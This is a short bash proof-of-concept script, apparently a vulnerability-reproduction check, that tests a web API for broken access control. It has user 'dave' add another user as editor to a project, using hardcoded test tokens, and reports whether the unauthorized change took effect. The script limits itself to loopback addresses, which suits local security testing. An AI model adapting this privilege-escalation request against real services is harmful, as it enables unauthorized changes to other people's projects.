#!/usr/bin/env bash
set -uo pipefail
verdict(){ case "$1" in reproduced) echo reproduced; exit 0;; not_reproduced) echo not_reproduced; exit 1;; *) echo inconclusive; exit 2;; esac; }
LOOPBACK_RE='^http://(127\.0\.0\.1|localhost|\[::1\]):[0-9]{1,5}/?$'
BASE="${1:-}"; [[ "$BASE" =~ $LOOPBACK_RE ]] || { echo "poc: loopback only" >&2; verdict inconclusive; }
BASE="${BASE%/}"
up(){ curl -s -o /dev/null --max-time 5 "$BASE/health"; }
req(){ curl -s --max-time 10 "$@"; }
up || verdict inconclusive

tok(){ case "$1" in alice) echo tok_alice;; bob) echo tok_bob;; carol) echo tok_carol;; dave) echo tok_dave;; moe) echo tok_moe;; erin) echo tok_erin;; frank) echo tok_frank;; none) echo "";; *) echo "$1";; esac; }
call(){ # who method path [json]  -> HTTP status
  local t; t=$(tok "$1"); local d="${4:-}"
  if [ -n "$d" ]; then curl -s -o /dev/null -w '%{http_code}' --max-time 10 -X "$2" -H "Authorization: Bearer $t" -H 'Content-Type: application/json' -d "$d" "$BASE$3"
  else curl -s -o /dev/null -w '%{http_code}' --max-time 10 -X "$2" -H "Authorization: Bearer $t" "$BASE$3"; fi; }
get(){ curl -s --max-time 10 -H "Authorization: Bearer $(tok "$1")" "$BASE$2"; }
newid(){ # who path json -> id of the created record
  curl -s --max-time 10 -X POST -H "Authorization: Bearer $(tok "$1")" -H 'Content-Type: application/json' -d "$3" "$BASE$2" \
    | python3 -c 'import sys,json; d=json.load(sys.stdin); print([v for v in d.values() if isinstance(v, dict)][0]["id"])'; }
before=$(get alice /api/projects/1/members); echo "$before" | grep -q '"user_id":4' || verdict inconclusive
call dave POST /api/projects/1/members '{"user_id":6,"role":"editor"}' >/dev/null
up || verdict inconclusive
after=$(get alice /api/projects/1/members)
echo "$after" | grep -q '"user_id":6' && verdict reproduced
verdict not_reproduced
